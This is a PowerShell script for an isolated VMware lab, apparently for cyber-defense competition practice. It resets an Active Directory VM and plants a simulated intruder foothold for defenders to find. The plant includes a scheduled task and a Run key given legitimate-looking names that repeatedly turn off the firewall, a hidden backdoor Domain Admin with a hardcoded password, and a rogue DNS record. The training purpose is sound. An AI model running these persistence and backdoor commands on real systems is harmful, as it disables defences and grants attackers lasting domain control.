<#
.SYNOPSIS
  Lab only: resets the AD VM to its verified snapshot, copies Bulwark in and plants a realistic Red Team
  foothold for practice or a demo. Never run this against anything but the isolated lab.
.DESCRIPTION
  Plants: firewall turned off, a SYSTEM scheduled task that turns it off every minute, a Run key that
  does the same, a backdoor Domain Admin, and a rogue round-robin A record on the scored DNS name.
#>
[CmdletBinding()]
param([string]$Snapshot = 'CCDC-domain-with-verified-scoring', [switch]$Force)
$ErrorActionPreference = 'Stop'
$lab = Split-Path -Parent (Split-Path -Parent $PSScriptRoot)
$vmrun = Join-Path ${env:ProgramFiles(x86)} 'VMware\VMware Workstation\vmrun.exe'
$vmx = Join-Path $lab 'vms\ad\ad.vmx'
if (!$Force -and (Read-Host "Type RESET to revert the AD VM to '$Snapshot' and plant the demo foothold") -ne 'RESET') { return }
if (@(& $vmrun -T ws list) -contains $vmx) { & $vmrun -T ws stop $vmx soft | Out-Null; Start-Sleep 5 }
& $vmrun -T ws revertToSnapshot $vmx $Snapshot | Out-Null; if ($LASTEXITCODE) { throw 'Snapshot revert failed.' }
# "start gui" passes its output handle to the VMware UI, so waiting on it never returns. Start headless; open the console after.
& $vmrun -T ws start $vmx nogui | Out-Null
$deadline = (Get-Date).AddMinutes(5)
do { Start-Sleep 8; $t = & $vmrun -T ws checkToolsState $vmx } until ($t -eq 'running' -or (Get-Date) -gt $deadline)
Write-Host 'Waiting for AD services...'; Start-Sleep 90
& (Join-Path $PSScriptRoot 'Push-BulwarkToLab.ps1')
& (Join-Path $PSScriptRoot 'Stage-ToolsForLab.ps1')
& (Join-Path $PSScriptRoot 'Stage-TestimoForLab.ps1')
$cred = Import-Clixml (Join-Path $lab 'state\secrets\ad-admin.clixml')
$auth = @('-T', 'ws', '-gu', $cred.UserName, '-gp', $cred.GetNetworkCredential().Password)
$plant = @'
for ($i = 0; $i -lt 36; $i++) { try { Get-ADDomain | Out-Null; Get-DnsServerZone ad.ccdc.test | Out-Null; break } catch { Start-Sleep 5 } }
schtasks /create /tn "MicrosoftEdgeUpdateTaskMachineCoreSvc" /sc minute /mo 1 /ru SYSTEM /tr "netsh advfirewall set allprofiles state off" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v SecurityHealthUpdate /d "powershell -w hidden -c Set-NetFirewallProfile -All -Enabled False" /f
net user svc-backup Rt7x!Qp2Lm9z /add /domain
net group "Domain Admins" svc-backup /add /domain
Add-DnsServerResourceRecordA -ZoneName ad.ccdc.test -Name ccdc-ad -IPv4Address 172.20.240.66
netsh advfirewall set allprofiles state off
'@
& $vmrun @auth runProgramInGuest $vmx 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' -NoProfile -EncodedCommand ([Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($plant))) | Out-Null
Start-Process -FilePath (Join-Path (Split-Path $vmrun) 'vmware.exe') -ArgumentList ('"' + $vmx + '"')
Write-Host 'Demo DC ready. In the VM console double-click C:\Bulwark\Bulwark.cmd and start on "Start here".'
